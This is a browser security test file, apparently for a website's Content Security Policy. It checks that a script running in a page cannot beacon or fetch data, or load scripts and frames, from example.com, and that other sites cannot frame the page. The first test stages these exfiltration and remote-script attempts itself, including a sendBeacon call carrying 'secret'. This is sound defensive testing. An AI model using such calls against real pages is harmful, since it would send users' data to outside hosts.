// What a script that reached a page could do with what it reads there.
import { afterAll, beforeAll, expect, setDefaultTimeout } from 'bun:test'
import type { Browser } from 'playwright-core'
import { openPage, test, useBrowser } from './browser'
import { startSite, type Site } from './site'

setDefaultTimeout(120_000)

let site: Site
let browser: Browser

beforeAll(async () => {
  site = await startSite()
  browser = await useBrowser()
})

afterAll(async () => {
  await site.stop()
})

test("a page can't send data to another site, nor load its scripts", async () => {
  const { page, close } = await openPage(browser, site)
  const reached: string[] = []
  await page.route('https://example.com/**', async (route) => {
    reached.push(route.request().url())
    await route.fulfill({ body: '', headers: { 'Access-Control-Allow-Origin': '*' } })
  })
  await page.goto('/')
  const blocked = await page.evaluate(async () => {
    const directives: string[] = []
    document.addEventListener('securitypolicyviolation', (event) => {
      directives.push(event.effectiveDirective)
    })
    const load = (tag: 'img' | 'script' | 'iframe') => {
      const element = document.createElement(tag)
      element.src = `https://example.com/${tag}`
      document.body.append(element)
    }
    load('img')
    load('script')
    load('iframe')
    navigator.sendBeacon('https://example.com/beacon', 'secret')
    await fetch('https://example.com/fetch').catch(() => undefined)
    await new Promise((resolve) => setTimeout(resolve, 500))
    return directives.toSorted()
  })
  expect(blocked).toEqual(['connect-src', 'connect-src', 'frame-src', 'img-src', 'script-src-elem'])
  expect(reached).toEqual([])
  await close()
})

test("another site can't show a page in a frame", async () => {
  const { page, close } = await openPage(browser, site)
  await page.route('https://example.com/', (route) =>
    route.fulfill({ contentType: 'text/html', body: `<iframe src="${site.url}/"></iframe>` }),
  )
  await page.goto('https://example.com/')
  await page.waitForTimeout(1000)
  // Read from the frame itself: looking for an element in a frame that WebKit refused never ends.
  const [, frame] = page.frames()
  const showsSite = () => document.querySelector('nav') !== null
  expect(await frame!.evaluate(showsSite)).toBe(false)
  await page.goto('/')
  expect(await page.evaluate(showsSite)).toBe(true)
  await close()
})
